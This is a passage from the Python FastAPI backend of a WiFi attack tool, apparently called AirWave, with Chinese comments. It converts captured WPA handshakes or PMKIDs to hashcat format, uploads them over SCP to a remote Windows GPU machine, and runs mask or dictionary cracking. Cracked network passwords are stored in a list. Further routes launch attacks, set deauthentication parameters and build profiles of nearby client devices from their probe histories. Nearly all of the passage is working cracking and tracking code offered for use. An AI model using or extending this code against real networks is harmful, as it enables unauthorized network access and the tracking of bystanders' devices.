        cap_file = f"{cap_prefix}-01.cap"
        if not got_handshake:
            total, from_ap, from_sta = eapol_counts(cap_file, bssid)
            if from_ap >= 1 and from_sta >= 1:
                got_handshake = True
            else:
                # 允许仅 M1 提取 PMKID：继续走转换，转换不出来再判定失败
                log_attack(f"未形成双向握手（EAPOL {total} 帧，AP→STA {from_ap}，STA→AP {from_sta}），尝试从 M1 提取 PMKID...")

        # ---- 阶段3: 转换哈希 ----
        with state_lock:
            attack_state["status"] = "converting"
        log_attack("转换为 hc22000 格式...")

        hash_file = "/tmp/wifi_attack_hash.hc22000"
        subprocess.run(["sudo", "rm", "-f", hash_file], capture_output=True)
        subprocess.run(["sudo", "hcxpcapngtool", "-o", hash_file, cap_file],
                       capture_output=True, text=True, timeout=60)

        if not os.path.exists(hash_file) or os.path.getsize(hash_file) == 0:
            diag = analyze_capture(cap_file, bssid, station_count, station_macs)
            fail = build_attack_failure(diag)
            log_attack("哈希转换失败：" + fail["summary"])
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = fail
            return

        hash_size = os.path.getsize(hash_file)
        log_attack(f"哈希文件生成成功，大小 {hash_size} 字节")

        # ---- 归档到资产目录 ----
        import re as _re
        _ts = time.strftime("%Y%m%d_%H%M%S")
        _safe_ssid = _re.sub(r'[^\w\-]', '_', essid)
        _safe_bssid = bssid.replace(":", "")
        _asset_cap = ASSETS_DIR / f"{_safe_ssid}_{_safe_bssid}_{_ts}.cap"
        _asset_hash = ASSETS_DIR / f"{_safe_ssid}_{_safe_bssid}_{_ts}.hc22000"
        subprocess.run(["sudo", "cp", cap_file, str(_asset_cap)], capture_output=True)
        subprocess.run(["sudo", "cp", hash_file, str(_asset_hash)], capture_output=True)
        subprocess.run(["sudo", "chmod", "644", str(_asset_cap), str(_asset_hash)], capture_output=True)
        log_attack(f"已归档到资产目录: {_asset_cap.name}, {_asset_hash.name}")

        # 复制到非sudo可读位置
        subprocess.run(["sudo", "cp", hash_file, "/tmp/wifi_hash_copy.hc22000"], capture_output=True)
        subprocess.run(["sudo", "chmod", "644", "/tmp/wifi_hash_copy.hc22000"], capture_output=True)

        # ---- 阶段4: 上传 Windows + Hashcat 破解 ----
        with state_lock:
            attack_state["status"] = "uploading"

        win_host = config.get("windows_host", "").strip()
        win_user = config.get("windows_user", "").strip()
        win_port = str(config.get("windows_port", 22))
        hashcat_path = config.get("hashcat_path", "C:\\Users\\7950x\\Desktop\\software i like\\AirWave\\hashcat-6.2.6\\hashcat.exe")
        mask = config.get("hashcat_mask", "?d?d?d?d?d?d?d?d")
        mode = config.get("hashcat_mode", "22000")

        if not win_host or not win_user:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "未配置 Windows 计算节点。请在「配置」页面填写 Windows IP 和用户名。"}
            return

        log_attack(f"上传哈希到 {win_user}@{win_host}...")

        # 工作目录 = hashcat.exe 上两级（AirWave 目录）
        _hp = hashcat_path.replace("\\", "/")
        work_dir = _hp.rsplit("/", 2)[0]
        hashcat_dir = _hp.rsplit("/", 1)[0]
        hashcat_exe = _hp.rsplit("/", 1)[-1]
        remote_hash = f"{hashcat_dir}/wifi_attack_hash.hc22000"
        remote_hash_rel = ".\\wifi_attack_hash.hc22000"
        r = subprocess.run(
            scp_cmd(config) + ["/tmp/wifi_hash_copy.hc22000", f"{win_user}@{win_host}:{remote_hash}"],
            capture_output=True, text=True, timeout=30,
        )
        if r.returncode != 0:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"SCP 上传失败: {r.stderr.strip()[:200]}"}
            return

        log_attack("上传成功，启动 Hashcat...")

        with state_lock:
            attack_state["status"] = "cracking"

        # 直接前台运行 hashcat（Windows SSH 非交互式会话中后台进程会立刻退出，必须前台运行）
        try:
            hashcat_cmd = build_hashcat_ps(config, remote_hash_rel, params)
        except ValueError as ve:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": str(ve)}
            return
        mode_txt = {"mask": "掩码暴力", "dict": "字典攻击", "hybrid6": "字典+掩码", "hybrid7": "掩码+字典"}.get(params.get("mode", "mask"), "掩码暴力")
        log_attack(f"Hashcat 运行中（{mode_txt}，GPU 加速）...")
        output = run_hashcat_stream(config, hashcat_cmd, timeout=3600)
        if output.endswith("TIMEOUT"):
            log_attack("Hashcat 运行超时（3600秒）")
            with state_lock:
                attack_state["status"] = "error"
                attack_state["result"] = {"error": "Hashcat 运行超时（3600秒），可缩小掩码空间或用字典"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        # 解析结果
        password = None
        if "Cracked" in output:
            for line in output.split("\n"):
                line = line.strip()
                if essid in line and ":" in line:
                    parts = line.split(":")
                    if len(parts) >= 5:
                        password = parts[-1].strip()
                        break
            if not password:
                for line in output.split("\n"):
                    line = line.strip()
                    if line.startswith("WPA*") or (bssid.replace(":", "").lower() in line.lower() and ":" in line):
                        parts = line.split(":")
                        if len(parts) >= 5:
                            password = parts[-1].strip()
                            break
        elif "Exhausted" in output:
            log_attack("掩码未命中，未找到密码")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {"error": "掩码未命中。请尝试更大的掩码空间或使用字典。"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        # 清理远程临时文件
        try:
            subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
        except Exception:
            pass

        # ---- 阶段5: 保存结果 ----
        if password:
            log_attack(f"破解成功！密码: {password}")

            known = load_known()
            known = [k for k in known if k["bssid"].lower() != bssid.lower()]
            known.append({
                "essid": essid,
                "bssid": bssid,
                "channel": channel,
                "password": password,
                "client": client_mac or "",
                "cracked_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
            save_known(known)

            with state_lock:
                attack_state["status"] = "success"
                attack_state["result"] = {"essid": essid, "bssid": bssid, "password": password}
        else:
            log_attack("未破解（掩码空间已耗尽或超时）。可尝试更长掩码或字典攻击。")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {
                    "error": "掩码未命中。建议增加掩码长度、使用字典攻击，或确认密码复杂度。",
                    "reasons": [
                        "握手已成功取得，Hashcat 也跑完了，只是候选空间里没有真实密码。",
                        "失败点不在抓包，而在掩码/字典覆盖范围：目标密码长度、字符集或特殊字符超出当前设置。",
                    ],
                    "missing": [
                        f"当前模式: {params.get('mode', 'mask')}，掩码: {params.get('mask') or '(未设置)'}，字典: {params.get('wordlist') or '(未选择)'}",
                        "需要包含真实密码的候选空间（更长掩码、更全字典）",
                    ],
                    "advice": [
                        "先用 weakpass_2_wifi 系列字典跑一遍，再按结果长度做定向掩码。",
                        "掩码长度每加 1 位，空间扩大 10 倍（?d），注意估算耗时。",
                        "确认目标密码是否含大小写混合或符号，纯数字掩码打不到。",
                    ],
                }

    except Exception as e:
        log_attack(f"发生错误: {str(e)}")
        with state_lock:
            attack_state["status"] = "error"
            attack_state["result"] = {"error": str(e)[:300]}


def run_attack_from_asset(filename: str, params: Optional[dict] = None):
    """从资产文件直接发起破解（跳过抓包）"""
    params = params or {}
    global attack_state
    with state_lock:
        attack_state = {"status": "starting", "log": [], "result": None, "target": {"bssid": "", "channel": 0, "essid": ""}}

    try:
        config = load_config()

        # 检查文件存在
        asset_path = ASSETS_DIR / os.path.basename(filename)
        if not asset_path.exists():
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"资产文件不存在: {filename}"}
            return
        if not asset_path.suffix == ".hc22000":
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "只有 .hc22000 哈希文件可以直接破解，.cap 文件需要先转换"}
            return

        # 从文件名解析 essid 和 bssid
        m = re.match(r"^(.+)_([0-9A-Fa-f]{12})_(\d{8}_\d{6})\.hc22000$", asset_path.name)
        if m:
            essid = m.group(1).replace("_", " ")
            bssid = ":".join([m.group(2)[i:i+2] for i in range(0, 12, 2)])
        else:
            essid = asset_path.stem
            bssid = "unknown"
        channel = 0
        client_mac = ""

        log_attack(f"从资产破解: {essid} ({bssid})")
        log_attack(f"资产文件: {asset_path.name} ({asset_path.stat().st_size} 字节)")

        # 复制到 /tmp
        subprocess.run(["cp", str(asset_path), "/tmp/wifi_hash_copy.hc22000"], capture_output=True)
        subprocess.run(["chmod", "644", "/tmp/wifi_hash_copy.hc22000"], capture_output=True)

        # ---- 上传 Windows + Hashcat 破解 ----
        with state_lock:
            attack_state["status"] = "uploading"
            attack_state["target"] = {"bssid": bssid, "channel": channel, "essid": essid}

        win_host = config.get("windows_host", "").strip()
        win_user = config.get("windows_user", "").strip()
        win_port = str(config.get("windows_port", 22))
        hashcat_path = config.get("hashcat_path", "")
        mask = config.get("hashcat_mask", "?d?d?d?d?d?d?d?d")
        mode = config.get("hashcat_mode", "22000")

        if not win_host or not win_user:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "未配置 Windows 计算节点。请在「配置」页面填写 Windows IP 和用户名。"}
            return

        log_attack(f"上传哈希到 {win_user}@{win_host}...")

        _hp = hashcat_path.replace("\\", "/")
        hashcat_dir = _hp.rsplit("/", 1)[0]
        hashcat_exe = _hp.rsplit("/", 1)[-1]
        remote_hash = f"{hashcat_dir}/wifi_attack_hash.hc22000"
        remote_hash_rel = ".\\wifi_attack_hash.hc22000"

        r = subprocess.run(
            scp_cmd(config) + ["/tmp/wifi_hash_copy.hc22000", f"{win_user}@{win_host}:{remote_hash}"],
            capture_output=True, text=True, timeout=30,
        )
        if r.returncode != 0:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"SCP 上传失败: {r.stderr.strip()[:200]}"}
            return

        log_attack("上传成功，启动 Hashcat...")
        with state_lock:
            attack_state["status"] = "cracking"

        try:
            hashcat_cmd = build_hashcat_ps(config, remote_hash_rel, params)
        except ValueError as ve:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": str(ve)}
            return
        mode_txt = {"mask": "掩码暴力", "dict": "字典攻击", "hybrid6": "字典+掩码", "hybrid7": "掩码+字典"}.get(params.get("mode", "mask"), "掩码暴力")
        log_attack(f"Hashcat 运行中（{mode_txt}，GPU 加速）...")
        output = run_hashcat_stream(config, hashcat_cmd, timeout=3600)
        if output.endswith("TIMEOUT"):
            log_attack("Hashcat 运行超时（3600秒）")
            with state_lock:
                attack_state["status"] = "error"
                attack_state["result"] = {"error": "Hashcat 运行超时（3600秒），可缩小掩码空间或用字典"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        password = None
        if "Cracked" in output:
            for line in output.split("\n"):
                line = line.strip()
                if essid in line and ":" in line:
                    parts = line.split(":")
                    if len(parts) >= 5:
                        password = parts[-1].strip()
                        break
            if not password:
                for line in output.split("\n"):
                    line = line.strip()
                    if line.startswith("WPA*") or (bssid.replace(":", "").lower() in line.lower() and ":" in line):
                        parts = line.split(":")
                        if len(parts) >= 5:
                            password = parts[-1].strip()
                            break
        elif "Exhausted" in output:
            log_attack("掩码未命中，未找到密码")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {"error": "掩码未命中。请尝试更大的掩码空间或使用字典。"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        try:
            subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
        except Exception:
            pass

        if password:
            log_attack(f"破解成功！密码: {password}")
            known = load_known()
            known = [k for k in known if k["bssid"].lower() != bssid.lower()]
            known.append({
                "essid": essid,
                "bssid": bssid,
                "channel": channel,
                "password": password,
                "client": client_mac or "",
                "cracked_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
            save_known(known)
            with state_lock:
                attack_state["status"] = "success"
                attack_state["result"] = {"essid": essid, "bssid": bssid, "password": password}
        else:
            log_attack("未破解（掩码空间已耗尽或超时）。")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {
                    "error": "掩码未命中。建议增加掩码长度、使用字典攻击，或确认密码复杂度。",
                    "reasons": [
                        "握手已成功取得，Hashcat 也跑完了，只是候选空间里没有真实密码。",
                        "失败点不在抓包，而在掩码/字典覆盖范围：目标密码长度、字符集或特殊字符超出当前设置。",
                    ],
                    "missing": [
                        f"当前模式: {params.get('mode', 'mask')}，掩码: {params.get('mask') or '(未设置)'}，字典: {params.get('wordlist') or '(未选择)'}",
                        "需要包含真实密码的候选空间（更长掩码、更全字典）",
                    ],
                    "advice": [
                        "先用 weakpass_2_wifi 系列字典跑一遍，再按结果长度做定向掩码。",
                        "掩码长度每加 1 位，空间扩大 10 倍（?d），注意估算耗时。",
                        "确认目标密码是否含大小写混合或符号，纯数字掩码打不到。",
                    ],
                }

    except Exception as e:
        log_attack(f"发生错误: {str(e)}")
        with state_lock:
            attack_state["status"] = "error"
            attack_state["result"] = {"error": str(e)[:300]}



# ============================================================
# FastAPI 路由
# ============================================================
app = FastAPI(title="WiFi Tool")


@app.middleware("http")
async def _no_store_api(request, call_next):
    """API 一律不缓存，避免浏览器回放上一轮的旧状态（例如空结果或 done）。"""
    response = await call_next(request)
    if request.url.path.startswith("/api/"):
        response.headers["Cache-Control"] = "no-store, max-age=0"
    return response


class ScanStartModel(BaseModel):
    duration: Optional[int] = None
    continuous: Optional[bool] = None


class ConfigModel(BaseModel):
    windows_host: str = ""
    windows_user: str = ""
    windows_password: str = ""
    windows_port: int = 22
    hashcat_path: str = "C:\\Users\\7950x\\Desktop\\software i like\\AirWave\\hashcat-6.2.6\\hashcat.exe"
    hashcat_mask: str = "?d?d?d?d?d?d?d?d"
    hashcat_mode: str = "22000"
    hashcat_workload: int = 2
    hashcat_device: int = 2
    hashcat_force: bool = True
    wordlist_dir: str = ""
    scan_duration: int = 45
    scan_refresh: int = 2
    scan_continuous: bool = True
    deauth_rounds: int = 3
    deauth_frames: int = 10
    deauth_wait: int = 18


class AttackModel(BaseModel):
    bssid: str
    channel: int
    essid: str
    mode: str = "mask"
    mask: str = ""
    charset: str = ""
    dictionary: str = ""
    workload: int = 2
    device: int = 2
    force: bool = True
    hash_mode: str = "22000"


@app.get("/", response_class=HTMLResponse)
async def index():
    return HTMLResponse(content=HTML_PAGE, headers={"Cache-Control": "no-store, max-age=0"})


@app.get("/api/config")
async def get_config():
    return load_config()


@app.post("/api/config")
async def post_config(cfg: ConfigModel):
    save_config(cfg.dict())
    return {"ok": True}



@app.post("/api/worker/test")
async def test_worker(cfg: ConfigModel):
    """测试 Windows 计算节点连通性和 Hashcat 可用性"""
    results = []
    def add_step(name, ok, detail=""):
        results.append({"name": name, "ok": ok, "detail": detail})
    c = cfg.dict()
    host = c["windows_host"].strip()
    user = c["windows_user"].strip()
    port = str(c.get("windows_port") or 22)
    hashcat_path = c["hashcat_path"].strip()
    if not host:
        add_step("配置检查", False, "Windows IP 未填写")
        return {"ok": False, "results": results}
    if not user:
        add_step("配置检查", False, "Windows 用户名未填写")
        return {"ok": False, "results": results}
    auth_type = "密码认证" if c.get("windows_password", "").strip() else "免密认证"
    add_step("配置检查", True, f"{user}@{host}:{port}（{auth_type}）")
    # SSH 连通性
    try:
        r = subprocess.run(ssh_cmd(c) + ["whoami"], capture_output=True, text=True, timeout=15)
        if r.returncode == 0 and r.stdout.strip():
            add_step("SSH 连接", True, f"登录用户: {r.stdout.strip()}")
        else:
            err = r.stderr.strip()[:200] or "返回码非0"
            add_step("SSH 连接", False, err)
            return {"ok": False, "results": results}
    except subprocess.TimeoutExpired:
        add_step("SSH 连接", False, "连接超时（10秒），请检查 IP、端口、防火墙和密码")
        return {"ok": False, "results": results}
    except Exception as e:
        add_step("SSH 连接", False, str(e)[:200])
        return {"ok": False, "results": results}
    # 系统信息
    try:
        r = subprocess.run(ssh_cmd(c) + [
            "powershell -Command \"[System.Environment]::OSVersion.VersionString; (Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory / 1GB\""],
            capture_output=True, text=True, timeout=15)
        if r.returncode == 0:
            lines = [x.strip() for x in r.stdout.strip().split("\n") if x.strip()]
            info = f"Windows {lines[0]}" if lines else "未知"
            if len(lines) > 1:
                try: info += f"，内存 {float(lines[1]):.1f} GB"
                except Exception: pass
            add_step("系统信息", True, info)
        else:
            add_step("系统信息", True, "（获取失败，不影响使用）")
    except Exception:
        add_step("系统信息", True, "（获取失败，不影响使用）")
    # GPU 检测
    try:
        r = subprocess.run(ssh_cmd(c) + ["nvidia-smi --query-gpu=name,memory.total --format=csv,noheader"],
                           capture_output=True, text=True, timeout=15)
        if r.returncode == 0 and r.stdout.strip():
            add_step("NVIDIA GPU", True, r.stdout.strip().split("\n")[0].strip())
        else:
            add_step("NVIDIA GPU", False, "未检测到 NVIDIA GPU，Hashcat 将无法 GPU 加速")
    except Exception:
        add_step("NVIDIA GPU", False, "检测失败")
    # Hashcat 文件
    if not hashcat_path:
        add_step("Hashcat 路径", False, "未配置 Hashcat 路径")
        return {"ok": False, "results": results}
    _hp = hashcat_path.replace("\\", "/")
    hashcat_dir = _hp.rsplit("/", 1)[0]
    hashcat_exe = _hp.rsplit("/", 1)[-1]
    try:
        r = subprocess.run(ssh_cmd(c) + [
            f"powershell -Command \"if (Test-Path '{hashcat_path}') {{ Write-Output 'EXISTS' }} else {{ Write-Output 'NOT_FOUND' }}\""],
            capture_output=True, text=True, timeout=15)
        if "EXISTS" in r.stdout:
            add_step("Hashcat 文件", True, hashcat_path)
        else:
            add_step("Hashcat 文件", False, f"文件不存在: {hashcat_path}")
            return {"ok": False, "results": results}
    except Exception as e:
        add_step("Hashcat 文件", False, str(e)[:200])
        return {"ok": False, "results": results}
    # Hashcat 版本
    try:
        r = subprocess.run(ssh_cmd(c) + [
            f"powershell -Command \"cd '{hashcat_dir}'; .\\{hashcat_exe} --version\""],
            capture_output=True, text=True, timeout=20)
        version = r.stdout.strip().split("\n")[0].strip() if r.stdout.strip() else ""
        if version:
            add_step("Hashcat 运行", True, f"版本 {version}")
        else:
            add_step("Hashcat 运行", False, (r.stderr.strip() or "执行失败")[:200])
            return {"ok": False, "results": results}
    except Exception as e:
        add_step("Hashcat 运行", False, str(e)[:200])
        return {"ok": False, "results": results}
    all_ok = all(r["ok"] for r in results)
    return {"ok": all_ok, "results": results}
@app.post("/api/scan/start")
async def start_scan(req: Optional[ScanStartModel] = None):
    config = load_config()
    if req is not None and req.continuous is not None:
        continuous = req.continuous
    else:
        continuous = config.get("scan_continuous", False)
    if req is not None and req.duration:
        dur = 0 if continuous else int(req.duration)
    else:
        dur = 0 if continuous else int(config.get("scan_duration", 45))
    # 继续扫描不覆盖已有结果：把当前结果作为新扫描的种子
    with state_lock:
        prev_aps = list(scan_state.get("aps") or []) if continuous else []
        prev_unassoc = list(scan_state.get("unassociated") or []) if continuous else []
    t = threading.Thread(target=run_scan,
                         args=(dur, continuous,
                               prev_aps if prev_aps else None,
                               prev_unassoc if prev_unassoc else None),
                         daemon=True)
    t.start()
    return {"ok": True}


@app.post("/api/scan/stop")
async def stop_scan():
    global scan_stop_flag
    scan_stop_flag = True
    return {"ok": True}


@app.get("/api/library")
async def library_search(q: str = ""):
    """按 BSSID/ESSID 查询永久 WiFi 资源库。"""
    lib = load_library()
    ql = (q or "").strip().lower()
    items = []
    for rec in lib["aps"].values():
        # 支持按 BSSID / SSID / 客户端 MAC 查询
        hay = str(rec.get("bssid", "")) + " " + str(rec.get("essid", ""))
        if ql and ql not in hay.lower():
            client_hit = any(ql in str(mac).lower() for mac in (rec.get("clients") or {}))
            if not client_hit:
                continue
        # 兼容旧库：返回时补齐新字段
        for f, default in (("frequency", 0), ("auth_mode", ""), ("vendor", ""), ("type", "WIFI"),
                           ("best_rssi", None), ("last_rssi", None), ("beacons", 0), ("ivs", 0), ("lan_ip", "")):
            rec.setdefault(f, default)
        if not rec.get("frequency"):
            rec["frequency"] = channel_to_frequency(rec.get("channel", ""))
        if not rec.get("auth_mode"):
            rec["auth_mode"] = build_auth_mode(rec.get("privacy", ""), rec.get("cipher", ""), rec.get("authentication", ""))
        scans = rec.get("scans") or []
        # 旧版/外部导入记录可能只有 scans，没有聚合字段，这里回退计算
        if not rec.get("first_seen") and scans:
            rec["first_seen"] = min((s.get("at", "") for s in scans if s.get("at")), default="")
        if not rec.get("last_seen") and scans:
            rec["last_seen"] = max((s.get("at", "") for s in scans if s.get("at")), default="")
        if not rec.get("scan_count"):
            rec["scan_count"] = len(scans)
        if not rec.get("total_scan_seconds"):
            rec["total_scan_seconds"] = sum(int(s.get("duration", 0) or 0) for s in scans)
        item = dict(rec)
        item["client_count"] = len(rec.get("clients") or {})
        items.append(item)
    items.sort(key=lambda x: x.get("last_seen", ""), reverse=True)
    devices = _library_devices_with_fallback(lib)
    unassoc_count = sum(1 for d in devices.values() if isinstance(d, dict) and d.get("association") != "associated")
    return {"ok": True, "count": len(items), "device_count": len(devices),
            "unassociated_count": unassoc_count,
            "updated_at": lib.get("updated_at", ""), "items": items}


def _library_devices_with_fallback(lib: dict) -> dict:
    """设备档案优先用 devices；旧库没有 devices 时从 AP 客户端补一份。"""
    devices = dict(lib.get("devices") or {})
    for ap in (lib.get("aps") or {}).values():
        if not isinstance(ap, dict):
            continue
        for mac, c in (ap.get("clients") or {}).items():
            key = str(mac).lower()
            if key in devices or not isinstance(c, dict):
                continue
            d = _device_default(key, c.get("last_seen") or c.get("sta_last_seen") or "")
            d["vendor"] = c.get("vendor", "")
            d["first_seen"] = c.get("first_seen") or c.get("sta_first_seen") or ""
            d["last_seen"] = c.get("last_seen") or c.get("sta_last_seen") or ""
            d["sta_first_seen"] = c.get("sta_first_seen", "")
            d["sta_last_seen"] = c.get("sta_last_seen", "")
            d["seen"] = c.get("seen", 0)
            d["best_rssi"] = c.get("best_rssi")
            d["last_rssi"] = c.get("last_rssi")
            d["packets"] = c.get("packets", 0)
            d["is_random"] = bool(c.get("is_random"))
            d["association"] = "associated"
            d["current_bssid"] = ap.get("bssid", "")
            d["current_essid"] = ap.get("essid", "")
            d["last_bssid"] = ap.get("bssid", "")
            d["last_essid"] = ap.get("essid", "")
            d["last_associated_at"] = c.get("last_seen", "")
            d["association_history"] = [{"at": c.get("last_seen", ""), "state": "associated",
                                        "bssid": ap.get("bssid", ""), "essid": ap.get("essid", "")}]
            d["probed_essids"] = _probe_list(c.get("probed_essids"))
            d["probe_history"] = [
                {"ssid": s, "count": 0, "first_seen": c.get("first_seen", ""), "last_seen": c.get("last_seen", "")}
                for s in d["probed_essids"]
            ]
            d["probe_events"] = []
            devices[key] = d
    for d in devices.values():
        if isinstance(d, dict):
            _apply_device_type(d, d.get("updated_at") or "")
    return devices


@app.get("/api/devices")
async def list_devices(q: str = ""):
    """列出所有设备档案（含已关联与未关联/探测中的设备）。"""
    lib = load_library()
    devices = _library_devices_with_fallback(lib)
    ql = (q or "").strip().lower()
    items = []
    for d in devices.values():
        if not isinstance(d, dict):
            continue
        if ql:
            hay = " ".join([
                str(d.get("mac", "")), str(d.get("vendor", "")),
                str(d.get("current_essid", "")), str(d.get("last_essid", "")),
                " ".join(_probe_list(d.get("probed_essids"))),
            ]).lower()
            if ql not in hay:
                continue
        item = dict(d)
        item["association"] = item.get("association") or "none"
        items.append(item)
    items.sort(key=lambda x: x.get("last_seen", ""), reverse=True)
    return {"ok": True, "count": len(items), "items": items}


@app.get("/api/device")
async def device_detail(mac: str):
    """单个设备档案：当前关联状态 + Probe 历史 + 状态变化。"""
    lib = load_library()
    devices = _library_devices_with_fallback(lib)
    key = (mac or "").strip().lower()
    d = devices.get(key)
    if not isinstance(d, dict):
        # 扫描进行中还没入库时，直接从内存里的 scan_state 生成临时档案
        with state_lock:
            live = scan_state
        now_str = time.strftime("%Y-%m-%d %H:%M:%S")
        started = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(live.get("started_at") or time.time()))
        stations = []
        for s in (live.get("unassociated") or []):
            if isinstance(s, dict) and str(s.get("mac") or "").strip().lower() == key:
                stations.append((s, ""))
        for ap in (live.get("aps") or []):
            for cmac, c in ((ap.get("clients") or {}).items()):
                if str(cmac).strip().lower() == key:
                    c = dict(c)
                    c.setdefault("bssid", ap.get("bssid"))
                    c.setdefault("mac", cmac)
                    c.setdefault("association", "associated")
                    stations.append((c, ap.get("essid") or ""))
        if stations:
            tmp = {}
            for s, essid in stations:
                _upsert_device(tmp, s, essid, started, now_str)
            d = tmp.get(key)
    if not isinstance(d, dict):
        return {"ok": False, "error": "没有这台设备的记录"}
    return {"ok": True, "device": d}


@app.get("/api/library/export")
def library_export():
    lib = load_library()
    stamp = time.strftime("%Y%m%d_%H%M%S")
    out = LIBRARY_DIR / f"airwave_library_{stamp}.json"
    out.write_text(json.dumps(lib, ensure_ascii=False, indent=1), encoding="utf-8")
    return FileResponse(str(out), media_type="application/json", filename=out.name)


@app.post("/api/library/import")
async def library_import(file: UploadFile = File(...)):
    try:
        data = json.loads((await file.read()).decode("utf-8"))
    except Exception as e:
        return {"ok": False, "error": f"JSON 解析失败: {e}"}
    if not isinstance(data, dict) or not isinstance(data.get("aps"), dict):
        return {"ok": False, "error": "格式不对：需要包含 aps 字段"}
    merge_library(data)
    return {"ok": True, "aps": len(load_library()["aps"])}


@app.get("/api/scan/status")
async def scan_status():
    with state_lock:
        return dict(scan_state)


@app.get("/api/scans")
async def list_scans():
    """列出历史扫描记录"""
    scans = []
    for f in sorted(SCANS_DIR.glob("scan_*.json"), key=lambda x: x.stat().st_mtime, reverse=True):
        try:
            with open(f, "r", encoding="utf-8") as fh:
                data = json.load(fh)
            scans.append({
                "filename": f.name,
                "timestamp": data.get("timestamp", ""),
                "duration": data.get("duration", 0),
                "ap_count": data.get("ap_count", 0),
                "size_kb": round(f.stat().st_size / 1024, 1),
            })
        except Exception:
            continue
    return {"scans": scans}


@app.get("/api/scans/{filename}")
async def load_scan(filename: str):
    """加载历史扫描结果到当前状态"""
    global scan_state
    safe_name = os.path.basename(filename)
    fpath = SCANS_DIR / safe_name
    if not fpath.exists():
        return {"ok": False, "error": "扫描记录不存在"}
    try:
        with open(fpath, "r", encoding="utf-8") as f:
            data = json.load(f)
        with state_lock:
            scan_state = {
                "status": "done",
                "aps": data.get("aps", []),
                "unassociated": data.get("unassociated", []),
                "started_at": None,
                "duration": data.get("duration", 0),
                "source": "loaded",
                "loaded_timestamp": data.get("timestamp", ""),
                "scan_file": safe_name,
            }
        return {"ok": True, "ap_count": len(data.get("aps", [])),
                "unassociated_count": len(data.get("unassociated", []))}
    except Exception as e:
        return {"ok": False, "error": str(e)}


@app.delete("/api/scans/{filename}")
async def delete_scan(filename: str):
    """删除历史扫描记录"""
    safe_name = os.path.basename(filename)
    fpath = SCANS_DIR / safe_name
    if fpath.exists():
        fpath.unlink()
    return {"ok": True}


@app.post("/api/attack/start")
async def start_attack(attack: AttackModel):
    params = attack.dict()
    t = threading.Thread(target=run_attack, args=(attack.bssid, attack.channel, attack.essid, params), daemon=True)
    t.start()
    return {"ok": True}


class AssetAttackModel(BaseModel):
    filename: str
    mode: str = "mask"
    mask: str = ""
    charset: str = ""
    dictionary: str = ""
    workload: int = 2
    device: int = 2
    force: bool = True
    hash_mode: str = "22000"


@app.post("/api/attack/from_asset")
async def attack_from_asset(req: AssetAttackModel):
    params = req.dict()
    t = threading.Thread(target=run_attack_from_asset, args=(req.filename, params), daemon=True)
    t.start()
    return {"ok": True}


# ---- 字典 ----
@app.get("/api/wordlists")
async def get_wordlists():
    cfg = load_config()
    if not cfg.get("windows_host") or not cfg.get("windows_user"):
        return {"ok": False, "error": "未配置 Windows 计算节点", "files": []}
    try:
        files = list_wordlists(cfg)
        return {"ok": True, "dir": _wordlist_dir(cfg), "files": files}
    except Exception as e:
        return {"ok": False, "error": str(e)[:200], "files": []}


class WordlistFilterModel(BaseModel):
    name: str
    length: int = 8
    charset: str = "lower_digit"


@app.post("/api/wordlists/filter")
async def filter_wordlist_api(req: WordlistFilterModel):
    cfg = load_config()
    if not cfg.get("windows_host") or not cfg.get("windows_user"):
        return {"ok": False, "error": "未配置 Windows 计算节点"}
    try:
        return filter_wordlist(cfg, req.name, req.length, req.charset)
    except subprocess.TimeoutExpired:
        return {"ok": False, "error": "过滤超时（字典可能过大）"}
    except Exception as e:
        return {"ok": False, "error": str(e)[:200]}


@app.get("/api/attack/status")
async def attack_status():
    with state_lock:
        return dict(attack_state)


@app.get("/api/known")
async def get_known():
    return load_known()


@app.delete("/api/known/{bssid}")
async def delete_known(bssid: str):
    known = load_known()
    known = [k for k in known if k["bssid"].lower() != bssid.lower()]
    save_known(known)
    return {"ok": True}


# ---- 资产管理 ----
@app.get("/api/assets")
async def list_assets():
    files = []
    for f in sorted(ASSETS_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if f.is_file() and f.suffix in (".cap", ".hc22000", ".pcap"):
            st = f.stat()
            ftype = "哈希文件" if f.suffix == ".hc22000" else "抓包文件"
            files.append({
                "name": f.name,
                "size": st.st_size,
                "size_human": f"{st.st_size/1024:.1f} KB" if st.st_size < 1024*1024 else f"{st.st_size/1024/1024:.2f} MB",
                "type": ftype,
                "modified": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(st.st_mtime)),
            })
    return files


@app.get("/api/assets/{filename}")
async def download_asset(filename: str):
    # 防止路径遍历
    safe_name = os.path.basename(filename)
    fpath = ASSETS_DIR / safe_name
    if not fpath.exists():
        return {"error": "文件不存在"}
    return FileResponse(str(fpath), filename=safe_name)


